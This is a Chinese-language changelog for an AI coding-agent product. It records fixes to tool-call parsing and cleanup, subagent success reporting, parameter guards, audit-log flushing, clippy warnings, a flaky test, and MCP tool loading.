- 配套细节：`dsml_tag_re` 同时收全角竖线 U+FF5C 与 ASCII `|`，且标签体内禁止跨行，
  避免流式截断留下的半个标签吞掉后面的正常正文；`dsml_artifact_span` 用**原文**算切除
  区间（规范化后的文本字节偏移与原文不对应），保证清洗出来的人工标签不会泄漏进历史；
  参数名漏在标签外的 `intent>` 形态会被读回成参数名并从正文里删掉。

#### 2｜双保险：认不出来的 DSML 块也必须走重试，而不是收尾

- `has_unparsed_tool_call_markers` 标记表新增 `｜DSML｜` / `|DSML|`（此前只有精确的
  `<｜DSML｜tool_calls>`）。该表是 Final 分支前的最后一道安全网：命中即判
  `TextToolCall` 重发，而不是把整段协议文本当最终回复、任务无总结静默终止。
- `looks_like_tool_call_anchor` 新增 `has_dsml_call_shape` 分支：要求 ≥2 个 DSML 标签
  且至少一个带 parameter/invoke/调用/`name=` 语义。单个残留标签（`<｜DSML｜ calls>`）
  刻意不算调用意图，否则每个碎片都会白白烧掉一轮推理。

#### 3｜`<｜DSML｜ calls>` 乱码为什么会被用户看见

- `strip_degenerate_tool_call_text` 的清洗规则此前只覆盖 `[tool_call: …]`、
  `<call_name>/<arg_name>/<arg_value>` 等形状，没有任何 DSML 规则。该函数是发前端
  （`InferenceComplete.content`）与写历史（两处 `history_content`）共同的最后一道清洗，
  所以补上 DSML 一处即同时修好「界面显示乱码」与「历史里留下乱码轨迹、模型下轮复读」。
- 清洗只剥标签、不吞正文：万一解析整体落空，剩下的参数值至少还是可读文本。
  `RE_DSML_RESIDUAL` 的 `>?` 让流式截断留下的半个标签也一并清掉。

#### 4｜「调用工具前必须先准备好必要参数」这条铁律为什么仍然失守

- 光靠提示词加不了这道闸。实测有两处结构性成因：
  1. **schema 与 executor 约束相反**：`edit_file` 的 `new_str` 描述只写「新内容」，
     `required` 又刻意置空（为让 executor 给自教学错误），模型读到的信号是「可选」，
     executor 却硬要它。现在 `old_str` / `new_str` 描述里写明「必填」，并补一条用法
     指南：删除内容要显式传空串，而不是省略 `new_str`。
     没有把 `new_str` 真写进 `required`：`executor.rs` 步骤 3.6 的 JSON Schema 预检
     （`SchemaValidator::validate_params`）跑在所有手写取参检查**之前**，一旦声明必需，
     模型收到的就只剩 `/new_str: "new_str" is a required property` 这种通用回执，
     手写回执里「删除传空串 + 正确形态示例」那段永远执行不到——正是
     `execute_todo_write` 注释里记过的「假防御」陷阱。约束靠描述说清，兜底靠 executor 回执。
  2. **守卫自己就在造假错误**：`required_params` 表与 executor 的真实取参口径不一致
     （`todo_write` 写成 `todo`、`search_files` 只认 `content` 而不认按文件名检索的
     `pattern`、路径只认 `file_path` 而不认 `path` / `file` 别名、path 可缺省的
     `list_directory` 被登记为必填、registry 里根本不存在的 `structured_edit` 仍留在表里）。
     守卫比 executor 更严 → 合法调用被框架抢先拒掉，用户看到的「缺必要参数」与真实
     原因无关。现改为**别名组**判定：某槽位的所有可接受写法都不存在才算缺参，回执里
     报出 `(path / file_path / file)` 这样的别名清单而不只是第一个名字。
  3. **拒绝之后不给方向，模型就原样重发**：会话事件 304 的调用参数是
     `file_path + intent + old_str`，确实没有 `new_str`——模型在表达删除，而工具语义里
     「省略」不等于「删除」。只回一句「缺少必需参数 new_str」它读不出该传什么，
     下一轮只能猜（309 那次猜对了：把要保留的下文包进 old_str 再传新值）。
     判定与文案因此抽成 `missing_params_message` 单独可测：缺的是 `new_str` 时，回执
     直接给出可照抄的 `"new_str": ""` 并写明「省略该参数不构成删除」。
- 同一形状在 2026-10-17 的 GUI 会话里又出现一次（任务是删掉一行未使用的 import，
  `edit_file` 报「缺少必需参数 new_str」）——不是单次抖动，是删除类改写的稳定走偏，
  所以修在描述/指南/回执三处而不是只加提示词。
- 另记录一处路径分叉（本次不改）：这条守卫只存在于 `process_tool_calls`（run_single
  路径），GUI/CLI 的流式路径没有它，所以两次事故里出现的都是 executor 的中文回执而不是
  框架的英文 `missing required parameter`。刻意不把守卫复制进流式路径——那里的
  executor 回执更具体，抢先拦截只会把好消息换成差消息。

#### 5｜同一个漂移在另外两条推理路径上完全没闸（本轮补，比主循环更隐蔽）

修完主循环后回头扫：`run_single` 与子代理循环对「工具调用被写成正文」**一道闸都没有**
（既不调 `recover_text_wrapped_tool_call`，也没有标记兜底重试与残留清洗）。后果分两级：

- `run_single`（CLI 单次执行 / 批量任务）：`tool_calls.is_empty()` 直接把整段协议文本
  当最终回复交差——与 GUI 那次「任务已完成」一模一样，只是换了条路径，之前以为修好了。
- **子代理更危险**：协议文本会被当作子代理的 ✅ 成功结论回灌给父代理，全程零报错。
  事故会话里 4 个子代理死了 2 个（事件 216：explore-3「连续 4 轮未产出任何正文或工具
  调用，已终止（避免空转冒充成功）」；事件 217：explore-2「第 7 次推理超时（240s 无响应）」），
  父代理接着就是用一段 DSML 收尾的（事件 334 → 337 的 `Done.output.Text`）——它的子代理
  只要出现同一种漂移，就会「成功地把乱码当成报告」交回来。

修法是把三道闸收敛成一个 `AgentLoop::reconcile_text_tool_call(content, tool_calls)`，
三条路径共用同一口径，不许各自再写一份：恢复 → **在清洗之前**判「是否仍是没被解析掉的
调用」→ 清洗残留。顺序是断言的一部分：先洗再判等于把协议漂移伪装成一段普通正文。

- 主循环 `step_decide` 保持原样（它早有等价三道闸，动它只是无谓的风险）。
- 两条新路径的重发都带次数上限（run_single 连续 3 轮、子代理沿用 `MAX_EMPTY_ROUNDS`），
  超限即**诚实报错**，不再拿协议文本冒充结论；与主循环 `TextToolCall` 分支一致，
  重发时保留该轮正文，否则纠正提醒会指向一条历史里不存在的消息。
- 顺带修掉子代理历史写入的一处口径：旧代码把原始 `content` 直接写进历史，
  清洗过的正文反而没进去 → 模型下一轮复读自己上一轮的乱码。

#### 6｜审计日志：`flush()` 每调一次就把整个环形缓冲再追加一遍

这条不来自事故会话，是跑 `cargo test --workspace` 时暴露的：`audit::tests::test_flush_and_load`
偶发失败，顺着查下去发现的是审计落盘本身的两个真实缺陷。

- **重复落盘**：`flush()` 序列化的是**整个** `recent_entries`（上限 1000 条），又以追加模式
  写文件。生产里 `SandboxGuard::flush_audit()` 会被反复调用，于是同一批操作被记成 N 份。
  审计日志是给合规看的证据，重复即失真；10 MB 轮转阈值也会被同一批条目反复撑爆，
  把真正的历史挤出文件。
- **驱逐即丢证据**（反方向）：条目被 `max_entries` 从环形缓冲驱逐、而它又还没落盘时，
  `flush()` 就再也看不到它——高频写入下最早那几次操作的记录会凭空消失。

修法是引入与环形缓冲分离的 `pending` 待写队列：`log()` 同时入队，`flush()` 只写「尚未落盘的
批次」并在写前 drain，因此幂等；序列化 / 打开 / 写盘任一步失败就把整批**原序放回队首**，
一次磁盘错误不销毁证据。`load()` 改为按 `entry.id` 去重，旧版本文件里已存在的重复行会被折叠。
队列类型选 `Arc<Mutex<VecDeque<_>>>` 有两处非显然的理由：`AuditLogger` 是 `Clone` 的，深拷贝
一份待写队列等于换个形式把重复落盘留下来；用 `Mutex` 而不是 `&mut self` 是为了保住
`flush(&self)` 的既有签名（`SandboxGuard::flush_audit(&self)` 依赖它）。持锁范围刻意不含
await——`MutexGuard` 不是 `Send`。

- 一处不把话说满：那次 `test_flush_and_load` 的 0/2 偶发失败与本条两个缺陷**没有必然因果**
  （`flush()` 全程 await，不存在「还没写完就去读」的竞态），所以不冒充已解释的现象；
  修完后该用例与新增用例连跑稳定通过。

#### 7｜master 上静静攒满一个版本的 22 处 clippy 告警

这条同样不来自事故会话，是本轮把质量门槛跑实之后暴露的：`ci.yml` 的 clippy job 只监听
`main` / `develop`，本仓只有 `master`（远端是 Gitee），这道门从未在 master 上真正跑过。
于是 `cargo clippy --workspace --all-targets -- -D warnings` 在 master 上是红的，22 处告警
分布在 core / tools / models / plugins / cli / gui 六个 crate。逐条比对过改动行号，
**没有一处落在本轮碰过的代码上**——它们全是 clippy 1.99 的新规则打在历史上已做到
「工作区零警告」的代码上。清零作为独立 chore 提交，排在修复与发版之间。

按类别：4 处 `double_must_use`、3 处 `question_mark`、5 处 `needless_borrow`、
3 处 `chunks_exact_to_as_chunks`，外加 `useless_format`、
`or_insert_with(Vec::new)` → `or_default`、`map_or(true, …)` → `is_none_or`、
`drain(..).collect()` → `mem::take`、`block_in_if_condition_scrutinee`、
`needless_range_loop`、`redundant_closure` 各 1 处。

- `double_must_use` 只能放行，不能"修"：`#[async_trait]` 展开后返回
  `Pin<Box<dyn Future>>`，这个类型本身就带 must_use，而源码里并没有 `#[must_use]` 可删。
  在 `ModelProvider` / `CheckpointCallback` / `SessionHistorySearcher` / `HookLlmProvider`
  四个 trait 上就地 `#[allow]`，每个都带一行理由注释。
- 13 处由 `cargo clippy --fix` 生成、9 处人工处理。自动修改逐条读 diff 复核，其中
  **一处被主动回退**：`config.rs` 注册表兜底里的 `chunks_exact(2)` → `as_chunks::<2>()`
  看着同义，其实不等价——`as_chunks` 在长度不整除时 panic，而这段代码是先把字节按 2
  切开解析成 UTF-16，之后才按 `value_type` 过滤（注释里明写了「DWORD/BINARY 等非字符串类型
  不作为密钥使用」）。也就是说奇数字节的 `REG_BINARY` 值原本只是丢掉尾部零头，改写后会
  在查找 API 密钥的路上 panic。改回不 panic 的 `chunks(2)` + `<[u8; 2]>::try_from(..).ok()`，
  行为与改动前完全一致，同样不触发 lint。GUI 那两处 `as_chunks` 保留：它们在测试里，
  输入是 UTF-16LE 再 Base64 的编码结果（必然偶数长度），真出现奇数就说明编码器坏了，
  panic 比静默截断更有用。
- 9 处人工处理 = 上面 4 个 `#[allow]` + 2 处 `question_mark` + 这处回退 + 下面两处。
  那两处值得单独交代，因为它们是"看着等价其实要动脑"的一类：
  `tail_excerpt` 的 `for i in start..probe_end { chars[i] }` 改成
  `chars[start..probe_end].iter().enumerate()`，边界字符集合与 `i + 1 < total` 守卫原样保留
  （末尾字符是换行时仍不当作边界，避免切出空串）；
  `if let Some(sid) = { self.session_id.clone() }` 去掉那层多余的块——clone 仍只在 scrutinee
  处求值一次，跨 await 使用快照的语义不变，clippy 报的是块内临时值的销毁时机误导。
- CI 的分支匹配没有在本次一起改：那属于工程配置变更，影响面与本次代码修复不同，另行处理。
  清零之后，本地这道门在 master 上第一次可用，后续新增 lint 会被本地发版流程挡住。

#### 8｜全量测试里那个约 10% 概率翻红的断言

本轮为把发布门跑实，`cargo test --workspace --no-fail-fast` 连跑了四次，其中一次
`sinocode-models` 冒出 1 个失败——
`network_retry::tests::retry_delay_capped_caps_at_60s`。不是环境问题，是断言本身写错了：

```rust
assert!(delay >= Duration::from_secs(50)); // 60s * 0.8 jitter
```

注释说 60s × 0.8，那就是 48s，断言却按下 50s。`jitter_duration` 的因子是
`80 + (seed % 41)`（均匀落在 80..=120），60s 封顶后 `600ms × factor`：因子 80/81/82/83
得到 48.0～49.8s，正好被这条断言判死——41 个取值里 4 个，约 10% 概率翻红。种子取自
`SystemTime::now().subsec_nanos()`，所以它取决于测试进程被调度的那一刻，跟代码改动无关。

改成按下界 48s 断言（与同文件 `retry_delay_falls_back_to_exponential_backoff` 里
`>= 800 && <= 1200` 的写法口径一致），并补注释说明这条界从何而来、以及旧断言为什么会 flaky。
连跑五次 `cargo test -p sinocode-models --lib network_retry` 全绿。

- 顺带说明为什么值得为一行断言单独立一节：发布脚本 `scripts/release.ps1` 里硬编码了一个
  flaky 白名单（`executor::tests::test_run_command_background`）来放行已知抖动。质量门里
  混着「按运气通过的用例」，下一次真回归就会被当成同一个抖动放过去。

### 收尾：那次失败调用本该删掉的 dead_code

`cargo check --workspace --all-targets` 现在**零告警**。事故会话当时正在删这三处
`dead_code`，其中一处正是被 `new_str` 缺失挡回去的：

- `AgentLoop::locked` 字段（写入后从未读取；事件 304 那次失败的 edit_file 删的就是它）
- `AgentLoop::tool_params`（无调用者，且表里还留着 `todo_write => "todo"` 这种与真实
  参数名相反的过时映射——正是第 4 节里守卫造假错误的同款病灶）
- `sinocode-tools` 的 `generate_edit_diff_probe`（`#[cfg(test)]` 转发壳，测试实际直连
  私有函数，它从未被引用）

### 回归测试

- `sinocode-core`：`REPRO_DSML_NO_WRAPPER` / `REPRO_DSML_LOCALIZED_TAGS` /
  `REPRO_DSML_STRAY_ARTIFACT` 三个夹具逐字取自事故会话，分别断言「恢复成可执行调用」
  「DSML 块判为待重试而非 Final」「残留片段被清空」；另加
  `repro_canonical_dsml_block_still_parses`（规范形状不得因重写回归）与
  `required_params_matches_executor_aliases`（守卫口径必须与 executor 一致）与
  `missing_new_str_receipt_teaches_empty_string_deletion`（缺参回执要教删除写法、
  且显式空串不得被守卫误拒）、
  `reconcile_text_tool_call_recovers_or_flags_but_never_fakes_completion`（能恢复的恢复、
  恢复不了的判重发、正常正文不误伤，且顺序为「判定早于清洗」）。
- `sinocode-core::subagent`：`test_text_written_tool_call_subagent_not_reported_success`
  用桩 provider 端到端锁住「协议正文不得当成子代理结论」——断言 success=false、
  回灌父代理的内容里没有协议标签、失败原因写明「无法解析」。
- `sinocode-tools`：`test_edit_file_missing_new_str_error_teaches_correct_shape`
  锁住回执的教学性（含别名、正确形态示例、删除要传空串），
  `test_edit_file_empty_new_str_deletes_matched_segment` 保证回执承诺的语义真的成立。
- `sinocode-sandbox`：`test_flush_is_idempotent_and_load_dedupes`（连 flush 三次磁盘仍只有
  2 行、后续新增条目只追加那一条、文件里同 id 的重复行被折叠）、
  `test_flush_covers_evicted_entries`（缓冲上限 2 却写 5 条，落盘后仍能完整读回 5 条）。
- 全量验证（2026-10-17 本机 GNU 工具链，取 clippy 清零与 flaky 修正之后的最终代码）：
  `cargo test --workspace --no-fail-fast` 32 个测试目标全绿，合计 3434 passed / 0 failed
  （库测口径：sinocode-core 2051、sinocode-tools 570、sinocode-models 275、
  sinocode-plugins 178、sinocode-sandbox 86）；`cargo check --workspace --all-targets`
  退出 0 且零告警；`cargo test -p sinocode-models --lib network_retry` 连跑 5 次全绿
  （第 8 节那条断言改之前，它的通过率由时钟尾数决定：41 个 jitter 取值里 4 个会翻红）。
- clippy 门槛：`cargo clippy --workspace --all-targets -- -D warnings` 退出 0
  （清零过程与一处被回退的自动修改见上文第 7 节）。

### 影响面

- 改了 `edit_file` 的参数描述与用法指南 → 工具 schema 参与静态系统提示词前缀，
  首次生效会有一次性的提示词缓存重暖（此后恢复正常命中）。
- 新增解析器辅助函数（`normalize_dsml_tags` 等）与标记表条目只扩大识别范围，
  不改变任何既有成功路径的语义。
- **行为面最大的一处**：`run_single` 与子代理循环新增闸后，原先会「静默成功」的漂移
  现在变成要么恢复成真实调用、要么重发、超限后**明确失败**。CLI 单次执行 / 批量任务 /
  并行子代理的返回值因此可能出现以前没有的失败态——这是有意收紧：拿协议文本当结论
  比报失败更贵。
- 四道闸的判定函数由私有改 `pub(crate)`（仅可见性，无行为变化）。
- 审计日志侧：`flush()` 的口径由「把内存里剩下的全量重刷一遍」改成「只写还没落盘的批次」。
  本仓没有依赖旧口径的调用者（`flush_audit` 只在 sandbox 测试里被调），但任何外部使用者
  若指望「flush 一次就把当前内存快照全量写盘」，语义已变。`load()` 现按 `entry.id` 折叠重复行。
- clippy 清零那 22 处、以及 `retry_delay_capped` 的下界断言，都不改运行时行为：前者是写法
  （唯一被回退的 `as_chunks` 恰恰因为会改行为），后者是把注释里写明的界补回断言。

### 有意未改（附理由）

- **审计日志在生产路径里仍然没有落盘时机**。`flush_audit()` 全仓只有 `guard.rs:406` 那一个
  测试调用者：正常运行时 `log()` 只往内存环形缓冲里写，进程退出后
  `sandbox_audit.jsonl`（Windows 默认 `%LOCALAPPDATA%\sinocode\sandbox\logs\`）里什么都没有。本轮修的是「一旦 flush 就别重复写、别丢被驱逐的条目」，把 flush 本身修对了；
  「谁来调它」是另一件事——可选的接法要么在 CLI / GUI 的关闭路径插一个 await 点，要么在
  `log()` 里按阈值或每条触发文件 I/O，而后者发生在沙箱裁决路径上、可能在持有 guard 锁时
  阻塞在磁盘（网络盘 / 杀软扫描场景下代价不可预估）。这两种都要改动运行时时序，超出
  「按事故会话收敛行为」这一轮的范围，且没有实测过的信心，故留作单独一轮，不混进这次发版。
- `ci.yml` clippy / test job 的分支匹配（只监听 `main` / `develop`，本仓是 `master`）没动：
  属于工程配置变更，改完会让所有历史告警立刻挡住每一次 push，需要单独规划。

### 其它

- 文本工具调用重试提示里的过时工具名 `list_files` 改为 schema 中的规范名
  `list_directory`。`list_files` 作为别名仍能执行，但提示与 schema 说法不一致，
  会把模型引导到它在本轮工具列表里找不到的名字上。

## [1.0.479] — 2026-10-16

### 修复 2026-10-16 20:26 会话暴露的五类问题

- **背景**（会话取证 `~/.sinocode/sessions/session_202610162023136260001.json`）：
  `<summary-start>` 出现 13 次、`reasoning_content` 15 条、`[tool_call: …]` 文本化渲染
  1 处、`Start-Sleep` 6 次、`read_tool_result` 轮询 33 次。

#### 1｜`<function=NAME>` 文本工具调用未执行（白烧两轮推理）

- 新增第 7 种解析器 `parse_function_tag_format`（`agent.rs`）：覆盖
  `<tool_call><function=NAME><parameter=intent>…</parameter></function></tool_call>`
  这类「XML 参数体 + 无 `invoke` 锚点」的退化输出。此前格式 2 要求 `<tool_call>`
  内是 JSON、格式 5 要求 `<invoke name=`，六个解析器全部落空 → 分类器判
  `TextToolCall` → 连发两轮「你提到了要执行的操作，但没有实际调用工具」。
- 同步放宽 `looks_like_tool_call_anchor` 与 `has_unparsed_tool_call_markers`
  （新增 `<function=` / `<function name=`），避免只加解析器仍落空时静默收尾。

#### 2｜`[tool_call: <call_name>…]` 原始文本泄露给用户

- `recover_text_wrapped_tool_call` 的早退分支（已有原生 tool_calls 时）此前直接
  `return 0`，正文原样发前端并写入历史。现改为「只清洗、不解析」：新增
  `strip_degenerate_tool_call_text`，剥掉 `[tool_call: …]`、`<tool_call>…</tool_call>`、
  `<call_name>/<arg_name>/<arg_value>` 成对标签，并接入两处 `history_content` 写入点
  （防止模型下一轮复读自己的垃圾轨迹）。

#### 3｜派发子代理后立即轮询 + `Start-Sleep` 空转

- 跨迭代去重键归一化：由只认 `tool_call_id` 改为 `tool_call_id` **或** `id` 别名
  （模型改用 `id` 时键永不命中 → 每次放行 → 连续空转）；同一键第 2 次起文案升级为
  硬指令「请立即结束本轮回复，不要再调用任何工具」。
- `run_subagents_parallel` 派发占位文案重写：旧文案主动邀请模型「可调用
  read_tool_result 查询进度」，现改为「明确劝阻立即轮询 + 禁止 Start-Sleep 空转 +
  仅确需确认进度时才查」。
- `poll_repeat_state` 改为每用户轮次清空（顺带消除长会话下的无界增长）。

#### 4｜总结重复输出 13 份

- 根因：强总结门控因 todo 清单长期不同步而被反复拦截（上限 `MAX_GOAL_REACT`=12），
  模型每被拦截一次就重发一份总结。修复：新增 `strong_summary_gate_blocks` 计数器并
  每用户轮次复位，同一轮次**最多拦截 1 次**（给一次机会同步 todo / 补齐编号），
  之后强制放行。

#### 5｜工具调用轮次看不到思考 + 表格显示为原始 `|`

- 前端 `useAgent.push` 放行 content 为空的 `inference_complete`——其消费端
  `flushAssistant()` 才会产出「仅 reasoning」的助手条目（工具调用轮次的常态）；
  其余空 content 事件仍拦截，避免产生空气泡。
- 表格渲染（`gui/src/utils/summary.ts`）：`isTableLine` 由「仅首/尾带 `|`」放宽为
  「含 ≥2 个 `|` 一律原样保留」，两列松写（无句末标点 / 无行内代码）同样保留。
  修复 CJK 补换行把单元格拦腰截断 → GFM 表格解析失败 → 原始 `|` 源码外露。

### 有意未改（附理由）

- **不做 `sleep` 命令硬拦截**：现有命令守卫无此规则，新增正则易误伤脚本内的合法
  sleep；改用两处提示硬禁令覆盖。
- **不采用 `pending_end_turn` 结构性强制收尾**：提示阶梯 + 去重键归一化已从根因
  消除空转，避免过度设计引入状态机风险。
- **不动「推理超时自动切换备用模型」**：跨模型切换必然击穿 prompt cache，违反
  「不得破坏输入缓存命中」硬约束。

### 验证

- `cargo test -p sinocode-core`：2042 + 59 + 13 + 5 全通过（新增 5 个回归用例）；
- `cargo test -p sinocode-tools`：570 全通过；
- 前端 `npx tsc --noEmit` 无错、`npx vitest run` 349 通过（新增松写表格用例）。

## [1.0.478] — 2026-10-16

### 「工具使用」段改为显式的「调用工具的铁律」清单

- **背景**（用户要求）：把「调用工具之前必须先准备好必备的参数」作为调用工具的
  铁律之一写入系统提示词。此前该条以【硬约束】单条形式存在（1.0.4xx 加入），
  未与其余工具规则形成统一清单。
- 改动（`context.rs` `DEFAULT_SYSTEM_PROMPT`「工具使用」段）：段首加粗标注
  「调用工具的铁律（逐条遵守，违反即视为无效调用）」，其下列出 4 条铁律 ——
  1｜先备齐必备参数再调用（原【硬约束】措辞完整保留）；2｜工具名照抄不臆造；
  3｜路径与匹配按参数说明；4｜并行/串行分清楚。
- 回归测试 `test_system_prompt_requires_all_required_args_before_tool_call` 追加
  两条断言：锁定「调用工具的铁律」清单存在、且备齐参数为铁律第 1 条，防止后续
  被误删或降级。
- 该段属 Tier1 静态前缀：改动后已存在会话的前缀缓存重新预热一次（仅首次）。

## [1.0.477] — 2026-10-16

### MCP 工具按需加载（方案 A）：启用后不占每轮输入 token

- **背景**（会话实证）：新会话打招呼输入 token —— 不启用 MCP 5028，仅启用
  Tavily Search 7271，双 MCP 全启用 13136。根因是 MCP 工具全量 schema 注入
  每一轮请求，工具一多输入 token 线性膨胀，且与业务无关。
- 方案 A（两级加载）：MCP 工具默认停在**服务器目录**（`mcp_catalog`，BTreeMap
  保字节序确定），不进模型工具清单；Tier1 只多一段 `<mcp_servers>` 服务器清单行
  （约百级 token）。模型经 `search_tools` 元工具检索/展开，或直接盲调某 MCP 工具
  时自动展开，对应服务器的 schema 才在**下一轮**加载。
- 展开态会话内保持：每服务器每会话最多展开一次，重复展开为 no-op；MCP 刷新
  （unregister → 重注册）保留展开态标记，已展开工具刷新后仍在可见清单。
- 输入缓存不破坏：展开走延迟工具池 `late_arrivals` 尾部追加（append-only，
  前缀字节不变）；`<mcp_servers>` 清单段与展开/装载状态无关，展开前后字节一致；
  服务器清单由目录自动生成，未来新增 MCP 组件零硬编码。
- 兜底齐全：`registry.get()` 三重回退（活跃表 → 延迟池 → 目录，盲调不判
  「不存在」）；InvalidTool/纠错建议覆盖目录工具名；无 MCP 时零额外开销
  （`search_tools` 不注册、清单段为空）。
- 回归测试 7 个：registry 4 个（隐藏/展开/尾部追加、section 字节稳定、注销清理、
  get 回退）+ executor 3 个（`search_tools` 无 MCP 提示、query 检索命中展开一次、
  `server` 直接展开与未知服务器失败）。

### 「插话」中途指令被模型忽略（根因修复）

- **背景**（会话实证，`C:\Users\CY\.sinocode\sessions` 11:48 起会话）：用户用
  「插话」插入「息县的两份合并为一份，分别是文化局和旅游发展服务中心报送的。」，
  LLM 全程未收到也未回应。此前多次修补未果，本次定位到四层根因逐一修复：
- R-插话-001：GUI 会话的 agent 从未 `set_session_id`，插话队列 key 与 drain 查找
  key 错配（"default" vs 实际 session_id）→ 队列永远无人消费。现 lib.rs 接线
  `set_session_id`，`queue_user_steer`/`compress_context` 双侧 key 归一化兜底。
- R-插话-003：前端 E4 监听器只更新本地状态不真正发消息，且 `deliveredInterjectTextsRef`
  去重把已入列但未送达的文本挡掉 → 移除该去重、监听器真正 `sendMessage`。
- R-插话-004：`inject_soft_interrupts` 只改提示词不发流事件，UI 与历史均无痕 →
  现 emit User 流事件，插话以用户消息身份进入对话流。
- 气泡合并：`appendEvents` 对 user 事件就地回填 timestamp，与乐观渲染气泡合并
  而非重复显示。
- 回归测试 7 个：drain 消费、User 事件、气泡合并等全链路覆盖。

## [1.0.476] — 2026-10-16

### 上下文压缩提示文案精简（3 处）

- 「正在执行上下文压缩，请稍候...」压缩完成后自动消失：前端收到压缩摘要事件时
  移除该临时 warning 项（实时追加与会话重载两条路径均生效）。
- 「上下文已自动压缩（保留任务连续性）」→「上下文已自动压缩」。
- 「压缩后继续任务：跟随进度摘要继续执行，勿提前结束」→「压缩后继续任务」。

### 子代理批次等待上限 600s → 1800s（会话实证：两批全超时、结果全丢）

- **背景**（2026-10-16 08:33 会话实证，`session_202610160833197730000`）：两批
  深度审查子代理均在 600s 被「放弃等待（本次不再自动回填）」，失败文案与收尾
  提醒「缩小范围重派」被模型理解成**整批重派**，第二批同样 600s 超时——两批
  结果全部丢失、父代理白等 10+ 分钟。
- 修复 1：批次等待上限提升到 1800s（`SUBAGENT_BATCH_MAX_WAIT_SECS`，与默认
  会话级超时对齐）。600~1800s 间完成的批次由 poll 按成功正常回填，不再产生
  「超时放弃」中间态；收尾等待仍由 hard_cap（≤600s/轮）与 Agent 总超时兜底。
- 修复 2：超时放弃文案如实说明「批次仍在后台运行、已完成子代理结论可用
  `read_tool_result` 取回、不要用相同参数整批重复派发」；收尾提醒对超时的
  子代理批次单独给指引（只允许对未覆盖的子任务单独重派）。

### Goal Gate 反复拦截导致任务总结输出 2~3 遍

- **背景**（同会话实证）：总结被拦截后模型补做核验但**不更新 todo 状态**，
  下一轮 Gate 读到的仍是旧清单 → 同一原因反复拦截；且覆盖率检查把系统注入
  提醒（「压缩后继续任务」携带的确定性进度摘要）里的 todo 文本（P2-1 等）
  误认作用户原始任务清单编号（幽灵编号），进一步误拦合法总结。
- 修复 1：`extract_user_task_ids` 跳过 `<system-reminder>` 开头与压缩占位
  user 消息（`[历史消息摘要`/`[已压缩历史摘要`），幽灵编号不再触发拦截。
- 修复 2：拦截提示明确要求**先用 `todo_write` 把清单同步成真实状态**，且
  只输出一次总结，使下一轮 Gate 检查能通过。

### `<summary>` 标记泄露

- **背景**（同会话实证，事件 379/383）：模型把 `<summary-start>` 退化写成裸
  `<summary>`，写入历史后会话重载时原样显示为字面文本。
- 修复 1：后端 `strip_empty_link_refs` 与前端 `stripSummaryMarkers` 均剥离裸
  `<summary>`/`</summary>`（精确匹配，不误伤 `<summary-start>`/`<summary-end>`）。
- 修复 2：前端 `isTaskSummaryContent`/`splitSummaryContent` 兼容裸 `<summary>`
  （渲染为总结卡片而非普通文本）；后端 `detect_task_completion` 与
  `has_strong_summary_tag` 将其识别为强总结信号，减少「缺标准总结」误拦截。

## [1.0.475] — 2026-10-16

### 子代理结论摘要：无结构输出不再被摘成「自我矛盾的推理开头」

- **背景**（2026-10-15 会话实证，`session_202610152212372570000`）：`general-2` 的
  15 页结论是整段**推理散文**，「逐行验证」「结论」等词在自问自答中反复出现；
  旧摘要器的状态行筛选只看关键词，于是把「Hmm, let me reconsider…」
  「BUT — hold on…」这类**思维行**当成了结论行，父代理读到的是开头反复自我矛盾
  的推理，看不到任何结论，只能逐页翻完 15 页原文（多花 20 次 `read_tool_result`）。
- 修复 1：证据行/状态行都没捞到时的兜底，由「取开头」改为「取结尾」——无结构
  输出恰恰是违反交付物合同的产物，模型真正的判断落在结尾（新增 `tail_excerpt`）。
- 修复 2：无结构输出必须**先判出来**，且不引入任何关键词——按**行长分布**判定
  （结构化交付物必然是短行项目符号），段落式长行占多数即跳过两轮行筛选，
  直接取结尾结论区，从根上避免「含『验证』二字就算结论」。

### 推理超时上限：流式上限取 `max(inference_timeout, thinking_only_timeout)`

- **背景**：用户配置为 `inference_timeout_secs = 120`、`thinking_only_timeout_secs = 180`，
  但路由分支把 120s 总时长上限套在整个流式推理（含全量消费）外层，健康的
  长思考流在 120s 被掐断，180s 的纯思考判据根本没机会生效；回退非流式再耗
  120s 又超时 → 整个迭代重跑。实证 `路由推理超时` 共 36 次 / 7 个会话。
- 修复：流式路径上限取两者较大值；非流式回退仍用 `inference_timeout`。

### 跨迭代「重复轮询」去重（等待批次时反复读同一结论）

- **背景**：同轮去重（B2 内容指纹 / I4 只读同参）均在**每轮推理开始时清空**，
  跨迭代抓不到。实证：5 个连续迭代以同参数 `read_tool_result(batch_id)`，
  同一页还读了两遍。
- 修复 1：新增 `poll_repeat_state`（跨轮保留、内容变化自动重置），在共享的
  `finalize_tool_call` 中抑制「与上次完全一致」的 `read_tool_result` 返回，
  并给出「不要继续轮询，转去推进其它可独立完成的工作」的指引。
- 修复 2（关键）：运行中批次的进度文案每次都刷新「已运行约 N 秒」（见
  `BatchSnapshot::render_running`），若按原文取指纹，这类空转**永远抓不住**。
  新增 `normalize_poll_volatile` 只归一化这一个易变字段：`k/N` 与各子代理
  状态变化仍正常放行，分页头「页 i/n」不受影响（有单测钉住）。

### 子代理「实际落盘」账本：自述与磁盘真相分离

- **背景**（同上会话实证）：`general-3` 自述修好 `bullet.py` 三处，其中 `:52`
  边界项从未落盘；`general-2` 亦只报告未修改。父代理无法分辨「自述已修复」与
  「真的写进磁盘」，只能逐文件重读核实、再亲手改一遍。
- 修复：`SubagentResult` 新增 `files_written` / `write_failures`，由子代理
  **执行结果**（而非模型自述）在循环内如实累计；并行批次与单任务 `task` 两条
  路径的回交文案均新增「落盘:」行——全失败时显式标注其结论里的
  「已修复/已改动」**不可信**，部分失败时提示按文件逐项核实。

### 其它

- 新增回归测试：摘要 3 项（无结构单行 / 多行 / 段落式）、跨迭代轮询去重 2 项
  （含「只有运行秒数变化仍须抑制」与「k/N 变化必须放行」）、落盘账本文案 2 项、
  `SubagentResult` 序列化往返 1 项。
- 发版工具链修复：`scripts/build.ps1` 原先硬编码 `target\release\bundle\nsis`，
  而 `.cargo\config.toml` 的 `[build] target = "x86_64-pc-windows-gnu"` 会让产物
  落在 `target\<triple>\release\` —— 包已成功打出却在校验处报「未找到预期文件」并
  exit 1（本次发版实际踩中）。现按 `[build].target` 与 `CARGO_TARGET_DIR` 逐个
  候选目录定位，`pack_cli_zip.py` / `gitee_release.py` / `verify_release.py` 同步改用
  同一解析逻辑（此前会让附件「明明存在却被 SKIP」）。另：`gitee_release.py` 上传
  附件时不再按文件名推断 Content-Type —— 声明成 `application/zip` 会让 Gitee
  网关在传输中直接 RST（重试 5 次全失败），固定用 `application/octet-stream`。
